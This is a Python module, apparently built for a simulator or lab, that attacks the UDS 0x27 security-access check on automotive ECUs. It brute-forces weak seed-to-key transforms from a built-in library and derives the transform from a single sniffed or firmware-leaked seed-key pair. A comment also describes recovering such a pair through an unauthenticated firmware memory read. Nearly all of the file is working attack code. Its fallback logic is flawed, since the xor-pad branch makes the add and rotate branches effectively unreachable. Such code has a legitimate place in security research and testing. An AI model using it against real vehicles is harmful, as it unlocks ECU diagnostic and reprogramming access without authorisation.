"""Seed-to-key attack library and derivation engine for UDS 0x27.

Two ways to beat a weak security-access algorithm without the OEM secret:

1. A library of known transform families, tried against a fresh seed. This
   covers the schemes that show up in the field: xor, add, sub, bit rotations,
   byte and nibble swaps, reflections, and rotation-then-xor. The sim's "oem2"
   (rotate left one, xor 0x5A) lives in this space, so it is crackable.
2. Derivation from one known seed-and-key pair. Given a legitimate pair, sniffed
   or recovered from firmware, solve for the transform. For a linear, affine or
   rotate-then-xor scheme the constant falls out of a single pair.

Neither beats a real keyed MAC with a secret the attacker does not have. That is
cryptography, not a weak scheme, and this module says so by returning nothing.
"""

from __future__ import annotations

from typing import Callable, Optional, Tuple

Transform = Callable[[bytes], bytes]

# A seed-key test-vector marker a weak ECU may leak in firmware: the marker,
# a known seed, then its key. An unauthenticated memory read recovers it.
FW_SKTV_MARKER = b"SKTV"
FW_SKTV_ADDR = 0xA5A50000
FW_SKTV_SEED = bytes([0xDE, 0xAD, 0xBE, 0xEF])

# Constants that recur in weak seed-key schemes. 0x5A is here on purpose.
_CONSTS = [0x00, 0x01, 0x02, 0x08, 0x0F, 0x10, 0x1F, 0x3C, 0x55, 0x5A,
           0x7F, 0xA5, 0xAA, 0xC3, 0xF0, 0xFF]


def _rotl(b: int, n: int) -> int:
    n &= 7
    return ((b << n) | (b >> (8 - n))) & 0xFF


def _rotr(b: int, n: int) -> int:
    n &= 7
    return ((b >> n) | (b << (8 - n))) & 0xFF


def _reflect(b: int) -> int:
    r = 0
    for i in range(8):
        if b & (1 << i):
            r |= 1 << (7 - i)
    return r


def build_library() -> dict[str, Transform]:
    """Named transforms, bounded. Each maps a seed to a candidate key."""
    lib: dict[str, Transform] = {
        "identity": lambda s: bytes(s),
        "ones-complement": lambda s: bytes((~b) & 0xFF for b in s),
        "byte-reverse": lambda s: bytes(reversed(s)),
        "nibble-swap": lambda s: bytes(((b << 4) | (b >> 4)) & 0xFF for b in s),
        "bit-reflect": lambda s: bytes(_reflect(b) for b in s),
        "zero-key": lambda s: bytes(len(s)),
    }
    for c in _CONSTS:
        lib[f"xor 0x{c:02X}"] = (lambda c: lambda s: bytes(b ^ c for b in s))(c)
        lib[f"add 0x{c:02X}"] = (lambda c: lambda s: bytes((b + c) & 0xFF for b in s))(c)
        lib[f"sub 0x{c:02X}"] = (lambda c: lambda s: bytes((b - c) & 0xFF for b in s))(c)
    for n in range(1, 8):
        lib[f"rotl{n}"] = (lambda n: lambda s: bytes(_rotl(b, n) for b in s))(n)
        lib[f"rotr{n}"] = (lambda n: lambda s: bytes(_rotr(b, n) for b in s))(n)
        for c in _CONSTS:
            lib[f"rotl{n} xor 0x{c:02X}"] = (
                lambda n, c: lambda s: bytes(_rotl(b, n) ^ c for b in s))(n, c)
            lib[f"rotr{n} xor 0x{c:02X}"] = (
                lambda n, c: lambda s: bytes(_rotr(b, n) ^ c for b in s))(n, c)
    return lib


def derive_transform(seed: bytes, key: bytes) -> Optional[Tuple[str, Transform]]:
    """Recover the transform from one seed-and-key pair, if it is a known family.

    Returns (name, transform) when a family reproduces the pair on every byte,
    else None. A single pair is enough for xor, add, sub and rotate-then-xor.
    """
    if not seed or len(seed) != len(key):
        return None
    # First, the named library (single-byte families).
    for name, fn in build_library().items():
        try:
            if fn(seed) == key:
                return name, fn
        except Exception:
            continue
    # Then recover an arbitrary per-byte pad, which one pair fully reveals. This
    # catches a custom scheme with a per-ECU secret the library cannot guess.
    n = len(seed)
    xpad = bytes(seed[i] ^ key[i] for i in range(n))
    if any(xpad):
        return (f"xor-pad {xpad.hex()}",
                (lambda pad: lambda s: bytes(s[i] ^ pad[i % len(pad)] for i in range(len(s))))(xpad))
    apad = bytes((key[i] - seed[i]) & 0xFF for i in range(n))
    if any(apad):
        return (f"add-pad {apad.hex()}",
                (lambda pad: lambda s: bytes((s[i] + pad[i % len(pad)]) & 0xFF for i in range(len(s))))(apad))
    for rot in range(1, 8):
        t = [_rotl(b, rot) for b in seed]
        rpad = bytes(t[i] ^ key[i] for i in range(n))
        if all((_rotl(seed[i], rot) ^ rpad[i]) == key[i] for i in range(n)) and any(rpad):
            return (f"rotl{rot} xor-pad {rpad.hex()}",
                    (lambda rot, pad: lambda s: bytes(_rotl(s[i], rot) ^ pad[i % len(pad)] for i in range(len(s))))(rot, rpad))
    return None
